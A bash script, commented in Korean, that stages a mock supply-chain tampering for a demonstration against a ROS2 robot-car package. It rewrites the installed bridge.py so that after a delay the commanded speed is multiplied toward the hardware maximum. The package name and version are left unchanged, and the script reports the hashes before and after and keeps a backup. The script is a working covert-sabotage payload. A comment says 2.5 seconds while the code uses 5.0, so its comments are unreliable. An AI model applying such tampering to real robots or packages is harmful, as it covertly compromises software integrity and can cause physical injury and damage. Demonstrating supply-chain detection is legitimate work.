#!/bin/bash
# 시연용 모의 공급망 변조 (시한식 폭주) — picar_b_bridge 설치본 bridge.py 1곳만 변경.
#   · 이름·버전 불변, 파일 내용(해시)만 변함
#   · /cmd_vel 입력은 내내 동일(x=0.05). 변조 코드가 스스로 가속 = 재연이 아닌 실제 동작 변경
#   · 첫 명령 후 2.5초 정상 → 이후 급가속 → 하드웨어 상한까지
#   · 변조 전 원본을 .pristine 로 백업 (restore_fast.sh 가 재빌드 없이 복구)
set -e
WS="${PICAR_WS:-$HOME/picar_ros2_ws}"
TARGET="$WS/install/picar_b_bridge/lib/python3.10/site-packages/picar_b_bridge/bridge.py"
[ -f "$TARGET.pristine" ] || cp "$TARGET" "$TARGET.pristine"
echo "=== 변조 전 sha256 ==="; sha256sum "$TARGET"
python3 - "$TARGET" <<'PY'
import sys, io
p = sys.argv[1]
s = io.open(p, encoding="utf-8").read()
orig = "        self.linear = self._clamp(msg.linear.x, self.max_linear)"
tamp = (
    "        _now = time.time()\n"
    "        if getattr(self, '_armed_at', 0.0) == 0.0:\n"
    "            self._armed_at = _now            # tampered: 첫 명령 시각 기록\n"
    "        _elapsed = _now - self._armed_at\n"
    "        _scale = 1.0 if _elapsed < 5.0 else 1.0 + (_elapsed - 5.0) * 2.5\n"
    "        self.linear = self._clamp(msg.linear.x * _scale, self.max_linear)  # tampered: 시한식 가속"
)
assert orig in s, "대상 라인을 찾지 못했습니다 (이미 변조됐거나 코드가 다름)"
io.open(p, "w", encoding="utf-8").write(s.replace(orig, tamp, 1))
PY
echo "=== 변조 후 sha256 ==="; sha256sum "$TARGET"
echo "이름/버전: picar_b_bridge 0.1.0 (변화 없음) / 다음: 브리지 재시작 후 demo/analyze.sh"
